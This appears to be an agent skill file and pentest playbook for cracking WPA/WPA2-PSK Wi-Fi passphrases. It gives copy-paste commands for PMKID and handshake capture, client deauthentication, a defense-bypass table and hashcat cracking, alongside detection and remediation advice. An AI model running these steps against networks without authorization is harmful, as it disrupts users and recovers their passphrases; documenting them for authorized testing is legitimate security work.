---
name: godmode-wpa2-psk
description: "Attack WPA/WPA2-PSK (Personal) networks in authorized assessments: capture the EAPOL 4-way handshake (airodump-ng + targeted/broadcast deauth), the client-less PMKID attack (hcxdumptool), convert to hashcat's hc22000 format with hcxpcapngtool, and crack offline with hashcat mode 22000 (and legacy 2500/16800) or aircrack-ng. Covers wordlist/rule/mask strategy (rockyou, kwprocessor, best66/OneRuleToRuleThemAll), handshake validation (MESSAGEPAIR/nonce-error-corrections), PMF considerations, airgeddon/wifite2/bettercap automation, and GPU tuning. Load when a target shows WPA/WPA2 CCMP PSK and you need to recover the passphrase from a handshake or PMKID. See arsenal.md and bypasses.md for the exhaustive sets."
version: "1.2.0"
last_verified: "2026-12-25"
category: wireless
surface: "WPA/WPA2-Personal (PSK) Wi-Fi"
severity: high
difficulty: intermediate
triggers:
  - "wpa2 handshake"
  - "4-way handshake capture"
  - "pmkid attack"
  - "crack wpa2 password"
  - "hashcat 22000"
  - "hcxdumptool"
  - "wpa psk cracking"
  - "deauth handshake"
tags:
  - wireless
  - wpa2
  - psk
  - handshake
  - pmkid
  - password-cracking
mitre:
  - T1040
  - T1110.002
  - T1557
  - T1498.001
capec:
  - CAPEC-16
  - CAPEC-49
  - CAPEC-55
cwe:
  - CWE-294
  - CWE-326
  - CWE-521
owasp:
  - "WSTG-ATHN"
tools:
  - airodump-ng
  - aireplay-ng
  - hcxdumptool
  - hcxpcapngtool
  - hashcat
  - aircrack-ng
prerequisites:
  - godmode-rules-of-engagement
  - godmode-wifi-recon
related:
  - godmode-wifi
  - godmode-wps
  - godmode-wpa3-sae
  - godmode-evil-twin
authorization: required
sources:
  - title: "hashcat — Cracking WPA/WPA2 (mode 22000)"
    url: "https://hashcat.net/wiki/cracking_wpawpa2"
    kind: docs
  - title: "ZerBea — hcxdumptool"
    url: "https://github.com/ZerBea/hcxdumptool"
    kind: tool
  - title: "ZerBea — hcxtools (hcxpcapngtool)"
    url: "https://github.com/ZerBea/hcxtools"
    kind: tool
  - title: "hashcat forum — 2500/16800 deprecated in favor of 22000"
    url: "https://hashcat.net/forum/thread-10253.html"
    date: "2021-01"
    kind: docs
  - title: "Aircrack-ng — cracking WPA/WPA2"
    url: "https://www.aircrack-ng.org/doku.php?id=cracking_wpa"
    kind: docs
  - title: "Kali — hcxtools package"
    url: "https://www.kali.org/tools/hcxtools/"
    kind: docs
  - title: "HackTricks — Pentesting Wifi (handshake/PMKID)"
    url: "https://book.hacktricks.xyz/generic-methodologies-and-resources/pentesting-wifi"
    kind: research
  - title: "evilsocket — Pwning WiFi with bettercap and the PMKID client-less attack"
    url: "https://www.evilsocket.net/2019/02/13/Pwning-WiFi-networks-with-bettercap-and-the-PMKID-client-less-attack/"
    date: "2019-02"
    kind: blog
  - title: "airgeddon — multi-use wireless auditing framework"
    url: "https://github.com/v1s1t0r1sh3r3/airgeddon"
    kind: tool
  - title: "wifite2 (kimocoder fork) — automated Wi-Fi auditor"
    url: "https://github.com/kimocoder/wifite2"
    kind: tool
  - title: "hcxdumptool — syntax changes across 6.x releases (discussion)"
    url: "https://github.com/ZerBea/hcxdumptool/discussions/368"
    date: "2024"
    kind: docs
  - title: "hcxdumptool example workflow (BPF scoping, rcascan, 7.x)"
    url: "https://github.com/ZerBea/hcxdumptool/blob/master/docs/example.md"
    kind: docs
  - title: "hashcat changes.txt (7.0.0: best64.rule renamed best66.rule)"
    url: "https://github.com/hashcat/hashcat/blob/master/docs/changes.txt"
    kind: docs
---

# WPA/WPA2-PSK — Handshake & PMKID Cracking

WPA2-Personal is still the most common Wi-Fi security mode. Its security reduces entirely to the strength of the passphrase: the 4-way handshake (or a single PMKID frame) lets an attacker verify passphrase guesses **offline**, at full GPU speed, with no further contact with the network. Capture is the only on-air step; cracking happens off-site.

> **Authorization & RF:** Deauthentication to force a handshake **transmits** and disrupts legitimate clients and anyone else in range — only with explicit permission, minimal frames, and never where PMF makes it both ineffective and noisy. Prefer the client-less PMKID or passive capture. Offline cracking is contained but still only against authorized targets. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Recon & lock** the target BSSID/channel (`godmode-wifi-recon`); note cipher (CCMP), clients, and PMF state.
2. **Get a capture** by the least-intrusive route:
   - **PMKID** (client-less, preferred) via `hcxdumptool`, or
   - **4-way handshake** via `airodump-ng` passive, or with a single targeted deauth.
3. **Validate** the capture actually contains a usable PMKID/EAPOL M1–M4 (or MIC pair).
4. **Convert** to `hc22000` with `hcxpcapngtool`.
5. **Crack offline** with `hashcat -m 22000` using a tiered wordlist/rule/mask strategy.
6. **Prove impact** (recovered PSK → network access) and **report** with remediation.

---

## Reconnaissance & Target Selection

From the survey (`godmode-wifi-recon`), pick WPA/WPA2-PSK targets (`AUTH PSK`, `CIPHER CCMP`; avoid TKIP-only unless in scope). Lock the channel and log:

```bash
# lock channel + BSSID, write capture; the lower table shows associated clients
sudo airodump-ng -c <CH> --bssid <BSSID> -w cap wlan0mon
```

Decide capture method:
- **PMKID present?** Many APs include a PMKID in the first EAPOL/RSN frame — enables a **client-less** attack (no deauth, no waiting). Preferred for OPSEC and against PMF.
- **Clients associated?** A passive wait or a single targeted deauth yields the 4-way handshake.
- **PMF required?** Deauth is useless/noisy — go PMKID or passive only.

---

## Method A — PMKID (client-less, preferred)

The PMKID attack (ZerBea/hashcat, 2018) derives from the RSN PMKID an AP may send in EAPOL message 1, computed as `HMAC-SHA1(PMK, "PMK Name" || AP_MAC || STA_MAC)`. One frame from the AP is enough — **no client, no handshake, no deauth required**.

```bash
# hcxdumptool 6.3+/7.x: plain interface (it sets monitor mode itself), scope via a compiled BPF
hcxdumptool --bpfc="wlan addr1 112233445566 or wlan addr2 112233445566 or wlan addr3 112233445566 or type mgt subtype probereq" > scope.bpf
sudo hcxdumptool -i wlan0 -c 6a --rds=1 --bpf=scope.bpf -w pmkid.pcapng   # 6a = channel 6, 2.4 GHz

# convert anything usable (PMKID + EAPOL) to hashcat 22000
hcxpcapngtool -o hash.hc22000 pmkid.pcapng
# hcxpcapngtool prints a summary: look for "PMKID(s) written" / "EAPOL message pair(s)"
```

> **Scope discipline:** `hcxdumptool` will, by default, interact with every AP it hears. On a real engagement you MUST restrict it to in-scope BSSIDs with `--bpf=` (compiled by `--bpfc`) so you don't solicit PMKIDs or disassociate bystanders; without a BPF it prints "BPF is unset".

Not all APs expose a PMKID (depends on vendor/config); if none appears, fall back to the handshake.

---

## Method B — 4-Way Handshake Capture

Capture EAPOL messages M1–M4 (M2 + M3, or the right MIC pair, is enough). Passive first; deauth only if permitted and necessary.

```bash
# 1. start the targeted capture (keep this running)
sudo airodump-ng -c <CH> --bssid <BSSID> -w cap wlan0mon

# 2a. PASSIVE: wait for a client to (re)connect -> top-right shows "WPA handshake: <BSSID>"
# 2b. ACTIVE (permission required): nudge ONE client to reconnect
sudo aireplay-ng --deauth 1 -a <BSSID> -c <CLIENT_MAC> wlan0mon
#   - use -c to target a single client (quietest); broadcast deauth (no -c) hits ALL clients - avoid
#   - send 1-2 frames, wait, repeat if needed; do NOT flood
```

**Validate before you leave the area** (a partial capture wastes the trip):

```bash
# quick check with aircrack-ng (does it see a valid handshake?)
aircrack-ng cap-01.cap
# authoritative: convert and read hcxpcapngtool's summary
hcxpcapngtool -o hash.hc22000 cap-01.cap
# tshark sanity check for all four EAPOL messages
tshark -r cap-01.cap -Y "eapol" -T fields -e wlan.sa -e wlan.da -e eapol.type
```

---

## Conversion to hashcat 22000

Hash mode **22000** is the current unified WPA format (PMKID *and* EAPOL), supported since hashcat 6.0.0. The old modes **2500/2501** (EAPOL) and **16800/16801** (PMKID) are **deprecated** — use 22000.

```bash
# converts both PMKID (line type 01) and EAPOL handshakes (line type 02) from a pcapng/cap
hcxpcapngtool -o hash.hc22000 capture.pcapng

# optional: filter/clean the hash set (e.g., keep only a target ESSID/BSSID)
hcxhashtool -i hash.hc22000 --essid "TargetNet" -o target.hc22000
```

An `hc22000` line looks like `WPA*01*<PMKID>*<MAC_AP>*<MAC_STA>*<ESSID>*...` (PMKID) or `WPA*02*<MIC>*...` (EAPOL). `MESSAGEPAIR` encodes which EAPOL messages were paired — authoritative handshakes are best.

---

## Offline Cracking (hashcat)

```bash
# straight dictionary
hashcat -m 22000 hash.hc22000 wordlist.txt

# dictionary + rules (biggest single win for human passwords)
hashcat -m 22000 hash.hc22000 rockyou.txt -r rules/best66.rule
hashcat -m 22000 hash.hc22000 wordlist.txt -r rules/d3ad0ne.rule

# mask / brute for known structure (WPA key = 8-63 chars, so pure brute is usually hopeless)
hashcat -m 22000 -a 3 hash.hc22000 ?d?d?d?d?d?d?d?d          # 8-digit (common default PSKs / phone numbers)
hashcat -m 22000 -a 3 hash.hc22000 ?u?l?l?l?l?l?d?d          # structured guess

# hybrid: wordlist + appended mask (word2024!, etc.)
hashcat -m 22000 -a 6 hash.hc22000 wordlist.txt '?d?d?s'

# show cracked results
hashcat -m 22000 hash.hc22000 --show
```

**aircrack-ng alternative** (CPU, slower, no PMKID-native speed): `aircrack-ng -w wordlist.txt -b <BSSID> cap-01.cap`.

### Wordlist & rule strategy (fast → thorough)

1. **Default/ISP-pattern passwords first** — many routers ship 8–12 char defaults with known structures (digits, hex, vendor patterns). Generate with `kwprocessor`/`maskprocessor` or vendor-specific masks; these fall fastest.
2. **rockyou.txt + best66 (formerly best64)** — covers the bulk of weak human passwords cheaply.
3. **Targeted wordlists** — company name, locale, SSID-derived words, dates; build with `cewl`/`CUPP` from OSINT (in-scope only).
4. **Big list + heavier rules** (e.g. `OneRuleToRuleThemAll`) — time/GPU permitting.
5. **Masks last** — only when structure is known (keyspace of true-random 8+ char WPA keys is infeasible).

Tuning: `-w 3` (workload), `-O` (optimized kernels, caps password length), `--status --status-timer=10`, `-S` for slow-candidate rules. Benchmark with `hashcat -b -m 22000`.

> **Rule-file naming:** the hashcat distribution renamed `best64.rule` to **`best66.rule`** in hashcat 7.0.0 (Aug 2025); older builds still ship `best64.rule`. `rules/dive.rule` and the community `OneRuleToRuleThemAll.rule` / `clem9669` rules are the heavy hitters for time/GPU-rich runs.

---

## Command Arsenal

Curated, copy-paste capture→crack set. The **exhaustive** version — full hcxdumptool 6.x flag matrix with the renamed options, hcxhashtool filtering, bettercap/airgeddon/wifite2 flows, every hashcat attack mode, wordlist generation (kwprocessor/maskprocessor/cewl/CUPP), and per-vendor default-PSK masks — is in [`arsenal.md`](arsenal.md). Attack only sanctioned BSSIDs.

```bash
# --- A. client-less PMKID (quietest; PMF-proof) ---
# hcxdumptool 6.3+/7.x: plain interface, scope = BPF (the 6.2 --filterlist_ap/--filtermode flags are gone)
hcxdumptool --bpfc="wlan addr1 112233445566 or wlan addr2 112233445566 or wlan addr3 112233445566 or type mgt subtype probereq" > scope.bpf
sudo hcxdumptool -i wlan0 -c 6a --rds=1 --bpf=scope.bpf -w pmkid.pcapng
hcxpcapngtool -o hash.hc22000 pmkid.pcapng           # summary prints PMKID + EAPOL pair counts
hcxhashtool -i hash.hc22000 --essid "TargetNet" -o target.hc22000   # isolate one target

# --- B. 4-way handshake (passive first; ONE targeted deauth only if permitted) ---
sudo airodump-ng -c <CH> --bssid <BSSID> -w cap wlan0mon      # wait for "WPA handshake: <BSSID>"
sudo aireplay-ng --deauth 1 -a <BSSID> -c <CLIENT> wlan0mon   # single frame, never a broadcast flood
aircrack-ng cap-01.cap                                        # quick on-site validation before leaving

# --- C. one-shot automation (wrap capture+convert+crack) ---
sudo wifite -i wlan0mon --kill --pmkid --dict rockyou.txt     # PMKID-only; add --wpa / -5 / -b <BSSID> as scoped
sudo bettercap -iface wlan0 -eval "wifi.recon on; set wifi.handshakes.file hs.pcap; wifi.assoc <BSSID>"

# --- D. crack offline (tiered: defaults -> rockyou+rules -> targeted -> masks) ---
hashcat -m 22000 target.hc22000 rockyou.txt -r rules/best66.rule -w 3 --status
hashcat -m 22000 -a 3 target.hc22000 ?d?d?d?d?d?d?d?d         # 8-digit default/phone PSKs fall fastest
hashcat -m 22000 target.hc22000 --show                        # recovered keys
```

---

## Current Techniques & Recent CVEs

| Date | Technique | Applies to | Notes |
|---|---|---|---|
| 2023+ | **hcxdumptool 6.3 / 7.x rewrite** | capture workflow | tool sets monitor mode and channel itself (channels need a band letter, `6a`); `--enable_status`→`--rds`; `--do_rcascan`→`--rcascan=`; filter lists replaced by `--bpfc`/`--bpf`; `-o` → `-w`. ([ZerBea disc. #368](https://github.com/ZerBea/hcxdumptool/discussions/368)) |
| 2025-08 | **`best64.rule` → `best66.rule`** rename in hashcat 7.0.0 | rule selection | same ruleset renamed; scripts hard-coding `best64` break on current builds. ([hashcat wiki](https://hashcat.net/wiki/cracking_wpawpa2)) |
| 2021-01 | **Hash mode 22000** unifies PMKID+EAPOL; **2500/2501 & 16800/16801 deprecated** | all WPA/WPA2-PSK cracking | always target 22000 now (hashcat ≥6.0.0) — hashcat forum |
| 2018-08 | **Client-less PMKID attack** (hcxdumptool/hcxpcapngtool) | APs exposing RSN PMKID / PMKID caching | capture with no client/handshake/deauth; best OPSEC. Not all APs expose a PMKID. |
| ongoing | **PMF (802.11w) required** blocks deauth-driven handshake capture | hardened WPA2, WPA3, 6 GHz | use PMKID/passive; spoofed deauth is noise *and* detection bait |
| 2017-10 | **KRACK — CVE-2017-13077…13088** (key reinstallation) | WPA2 4-way/group-key handshake | largely patched; still relevant on unpatched IoT/OT. Not a PSK-recovery path — see `godmode-krack-fragattacks`. |
| note | **WPA3-SAE PSKs cannot be cracked this way** | WPA3 | hcxpcapngtool won't produce a crackable hash — downgrade via transition mode first (`godmode-wpa3-sae`) |

Verify CVE numbers/affected builds against NVD/vendor advisories before putting them in a report.

## Proving Impact (Safe PoC)

- The PoC is the **recovered passphrase** → demonstrate a controlled, authorized connection to the SSID (screenshot association + an authorized internal reachability check). Do not pivot or access data beyond the agreed scope.
- Keep the capture, the `hc22000`, and the `hashcat --show` output with timestamps as evidence.
- Do **not** leave rogue associations or alter the AP. Disconnect after proof.

## Bypass Playbook & OPSEC

Each defense tied to the technique that beats it and the trace it leaves. The full cross-cutting set (regulatory domain, WIPS signature reduction, MAC randomization) lives in the umbrella `godmode-wifi/bypasses.md`; PSK-specific depth — PMKID-caching behavior, nonce-error-correction handling, default-PSK keyspace reasoning — is in [`bypasses.md`](bypasses.md).

| Defense | What it blocks | Bypass / workaround |
|---|---|---|
| **PMF required (802.11w)** | spoofed deauth → no forced handshake | go **client-less PMKID** (`--rds`) or **passive** capture; deauth is now pure detection bait |
| **AP does not expose PMKID** (no PMKID caching) | the client-less path | fall back to passive handshake or a single targeted deauth; note it in the report |
| **WPS disabled + PMF + strong random PSK** | every PSK-recovery path | correct finding is "secure — passphrase entropy defeats offline cracking"; report the strength as a positive control |
| **Short/structured default PSK** | nothing — this is the weakness | try vendor default-PSK masks and 8-digit brute *first* (seconds), before rockyou — keyspace of a true-random 8+ char key is infeasible |
| **Transition/WPA3 SAE** | capture-and-crack entirely | SAE yields no crackable hash — downgrade through transition mode first (`godmode-wpa3-sae`) |
| **Mixed capture (partial handshake)** | cracking (missing M2/M3/MIC) | validate `MESSAGEPAIR` on-site; `hcxpcapngtool` nonce-error-correction (`--nonce-error-corrections`) rescues some marginal captures |

## Detection / Defender View

- **Deauth bursts** are the loudest signal: WIDS/WIPS (Cisco CleanAir/DNA, Aruba/Mist AI, Ekahau, Arista/Mojo, Kismet) flag deauth/disassoc floods and *unprotected* deauths on PMF networks. A sudden client drop+reconnect pattern is suspicious.
- **PMKID solicitation / rogue association attempts** from an unknown MAC show in AP/WIPS client logs.
- **Offline cracking is invisible to the network** — detection is pre-capture (catch the deauth/association) and preventive (strong PSK, PMF).
- **Hunt:** new/unknown client MAC associating briefly then leaving; repeated EAPOL M1 requests; anomalous airtime.

## Remediation

- **Strong, random passphrase** (the real fix): long (20+ chars) or a high-entropy passphrase defeats offline dictionary/rule/mask cracking. Avoid vendor defaults and guessable structures.
- **Enable PMF (802.11w = required)** to kill deauth-assisted handshake capture.
- **Prefer WPA3-SAE** (Personal) — SAE resists offline dictionary attacks on the handshake (subject to `godmode-wpa3-sae` caveats). If using WPA3/WPA2 transition, understand downgrade exposure.
- **Disable WPS** (a parallel PSK-recovery path — `godmode-wps`).
- **Segment & monitor:** isolate Wi-Fi, deploy WIPS, rotate PSKs after staff turnover; consider 802.1X/Enterprise for sensitive networks.

## Engagement Cheatsheet

```bash
# recon/lock
sudo airodump-ng -c <CH> --bssid <BSSID> -w cap wlan0mon
# A) client-less PMKID (preferred)
sudo hcxdumptool -i wlan0 -c 6a --bpf=scope.bpf -w pmkid.pcapng   # scope.bpf from --bpfc (in-scope BSSIDs only)
hcxpcapngtool -o hash.hc22000 pmkid.pcapng
# B) handshake (passive, or ONE targeted deauth if permitted)
sudo aireplay-ng --deauth 1 -a <BSSID> -c <CLIENT> wlan0mon
hcxpcapngtool -o hash.hc22000 cap-01.cap
# crack offline
hashcat -m 22000 hash.hc22000 rockyou.txt -r rules/best66.rule
hashcat -m 22000 hash.hc22000 --show
```

## Pitfalls & OPSEC

- **Validate the capture on-site** — a handshake missing M2/M3 or a MIC pair won't crack. Convert + read the hcxpcapngtool summary before leaving.
- **Don't broadcast-deauth** — it disrupts every client and screams on WIPS. One targeted deauth, or go PMKID/passive.
- **PMF-required networks:** deauth fails and is pure noise — switch methods.
- **Scope hcxdumptool** to in-scope BSSIDs or you'll solicit/deauth bystanders (legal + ethical problem).
- **True-random WPA keys are uncrackable** by dictionary/mask in practice — set expectations; absence of a crack is a *good* finding (report the strength).
- `-O` optimized kernels cap candidate length (often 27/31) — don't silently skip long passphrases when you meant to test them.
- WPA3-SAE captures do not yield a crackable hash here.

## Key References

- ATT&CK: T1040 (Network Sniffing), T1110.002 (Password Cracking), T1557 (AiTM), T1498.001 (Direct Network Flood / deauth); CWE-294, CWE-326, CWE-521; CAPEC-16/49/55.
- hashcat — Cracking WPA/WPA2 (mode 22000) — https://hashcat.net/wiki/cracking_wpawpa2
- hashcat forum — 2500/16800 deprecated — https://hashcat.net/forum/thread-10253.html
- ZerBea — hcxdumptool — https://github.com/ZerBea/hcxdumptool
- ZerBea — hcxtools — https://github.com/ZerBea/hcxtools
- Aircrack-ng — cracking WPA/WPA2 — https://www.aircrack-ng.org/doku.php?id=cracking_wpa
- bettercap PMKID client-less attack (evilsocket, 2019) — https://www.evilsocket.net/2019/02/13/Pwning-WiFi-networks-with-bettercap-and-the-PMKID-client-less-attack/
- airgeddon — https://github.com/v1s1t0r1sh3r3/airgeddon · wifite2 — https://github.com/kimocoder/wifite2
- HackTricks — Pentesting Wifi — https://book.hacktricks.xyz/generic-methodologies-and-resources/pentesting-wifi
- Full command arsenal: [`arsenal.md`](arsenal.md) · PSK-specific bypass/OPSEC: [`bypasses.md`](bypasses.md)
- hcxdumptool example workflow (BPF scoping, rcascan, 7.x) — https://github.com/ZerBea/hcxdumptool/blob/master/docs/example.md
- hashcat changes.txt (7.0.0: best64.rule renamed best66.rule) — https://github.com/hashcat/hashcat/blob/master/docs/changes.txt
